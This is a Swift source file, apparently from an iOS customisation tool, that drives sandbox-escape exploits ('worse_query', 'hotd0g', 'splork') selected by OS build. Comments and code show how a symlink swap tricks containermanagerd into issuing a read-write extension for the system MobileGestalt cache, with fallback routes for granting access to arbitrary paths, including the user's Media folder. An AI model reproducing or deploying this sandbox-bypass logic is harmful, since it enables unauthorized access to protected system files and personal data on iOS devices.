import Foundation
import Darwin

enum ExploitKind: String {
    case hotd0gWorse = "hotd0g + worse_query"
    case splork      = "splork (not linked)"
    case unknown     = "unknown"
}

enum SandboxError: Error, LocalizedError {
    case splorkNotLinked
    case grantFailed(String)

    var errorDescription: String? {
        switch self {
        case .splorkNotLinked:    return "splork exploit not linked in this build"
        case .grantFailed(let p): return "cannot grant sandbox access for \(p)"
        }
    }
}

struct SandboxManager {
    static let appGroup = "group.cc.forcequit.splork"

    private static var mgGranted = false
    private static let mgLock = NSLock()

    private static let mgCachesDir =
        "/private/var/containers/Shared/SystemGroup/"
        + "systemgroup.com.apple.mobilegestaltcache/Library/Caches"
    private static let mgPlistPath = mgCachesDir + "/com.apple.MobileGestalt.plist"

    static func currentBuild() -> String {
        var size = 0
        sysctlbyname("kern.osversion", nil, &size, nil, 0)
        guard size > 0 else { return "" }
        var buf = [CChar](repeating: 0, count: size)
        if sysctlbyname("kern.osversion", &buf, &size, nil, 0) == 0 {
            return String(cString: buf)
        }
        return ""
    }

    static func currentExploit() -> ExploitKind {
        let b = currentBuild()
        guard !b.isEmpty else { return .unknown }
        return b <= "24C5037i" ? .hotd0gWorse : .splork
    }

    // MARK: - write test

    /// Actual write test — access(W_OK) can lie about sandbox state, so we
    /// create and delete a temp file in the directory instead.
    private static func canWrite(dir: String) -> Bool {
        let probe = dir + "/.splork_probe_\(UUID().uuidString)"
        let ok = FileManager.default.createFile(atPath: probe, contents: Data())
        if ok {
            try? FileManager.default.removeItem(atPath: probe)
        }
        return ok
    }

    // MARK: - MobileGestalt grant

    /// Grant read-write access to the MobileGestalt Caches directory.
    ///
    /// `worse_query` is the only route that yields a **read-write** extension:
    /// it swaps `<appGroup>/Library/Caches` for a symlink pointing at the
    /// SystemGroup Caches path, then queries containermanagerd for the group's
    /// part 3. The daemon resolves the symlink and issues a read-write token
    /// for the resolved target.
    ///
    /// `create_dir: true` skips worse_query's own lstat pre-check — the target
    /// is not stat-able before we hold an extension, so that check would always
    /// bounce with -255. The daemon does the resolution itself; the symlink is
    /// enough.
    ///
    /// VoiceShortcuts (hd_grant) and LocalStorage (hd_fid_grant) both fall back
    /// to read-only extensions — useful for backup, useless for write.
    static func grantMobileGestalt() -> Bool {
        guard currentExploit() != .splork else {
            print("[grant] MobileGestalt: splork not linked")
            return false
        }

        mgLock.lock()
        defer { mgLock.unlock() }

        if mgGranted { return true }

        let altFlags = ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26

        // Route 1 — worse_query symlink with create_dir=true.
        // This is the only route that yields read-write for SystemGroup paths.
        let h = worse_query(mgCachesDir, appGroup, altFlags, true)
        if h > 0 {
            let writable = canWrite(dir: mgCachesDir)
            print("[grant] MobileGestalt via worse_query symlink (handle \(h), writable=\(writable))")
            mgGranted = true
            return true
        }
        print("[grant] worse_query symlink returned \(h)")

        // Route 2 — VoiceShortcuts bookmark (read-only, but still useful).
        if let r = hd_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let writable = canWrite(dir: mgCachesDir)
            print("[grant] MobileGestalt via hd_grant bookmark (writable=\(writable))")
            mgGranted = true
            return true
        }
        print("[grant] hd_grant bookmark failed")

        // Route 3 — LocalStorage fid.
        if let r = hd_fid_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let writable = canWrite(dir: mgCachesDir)
            print("[grant] MobileGestalt via hd_fid_grant (writable=\(writable))")
            mgGranted = true
            return true
        }
        print("[grant] hd_fid_grant failed")

        // Route 4 — verify any access.
        if access(mgCachesDir, R_OK) == 0 || access(mgPlistPath, R_OK) == 0 {
            let writable = canWrite(dir: mgCachesDir)
            print("[grant] MobileGestalt accessible via access() (writable=\(writable))")
            mgGranted = true
            return true
        }

        print("[grant] MobileGestalt: all routes failed")
        return false
    }

    /// True if the directory can actually be written to right now.
    static func mobileGestaltWritable() -> Bool {
        return canWrite(dir: mgCachesDir)
    }

    // MARK: - generic grant

    private static func tryExact(_ path: String) -> Bool {
        if path.contains("systemgroup.com.apple.mobilegestaltcache") {
            return grantMobileGestalt()
        }

        let alt = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26

        if worse_query(path, appGroup, alt, false) > 0 {
            print("[grant] \(path) → worse_query ok")
            return true
        }
        if let r = hd_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_grant bookmark ok")
            return true
        }
        if let r = hd_fid_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_fid_grant ok")
            return true
        }
        if path.hasPrefix("/private/var/mobile/Media") {
            if let r = hd_photos_grant(path), (r["ok"] as? Bool) == true {
                print("[grant] \(path) → hd_photos_grant ok")
                return true
            }
        }
        return false
    }

    static func grant(_ path: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(path) { return }
        let parent = (path as NSString).deletingLastPathComponent
        if !parent.isEmpty && parent != path, tryExact(parent) { return }
        throw SandboxError.grantFailed(path)
    }

    static func grantDirectory(_ dir: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(dir) { return }
        throw SandboxError.grantFailed(dir)
    }
}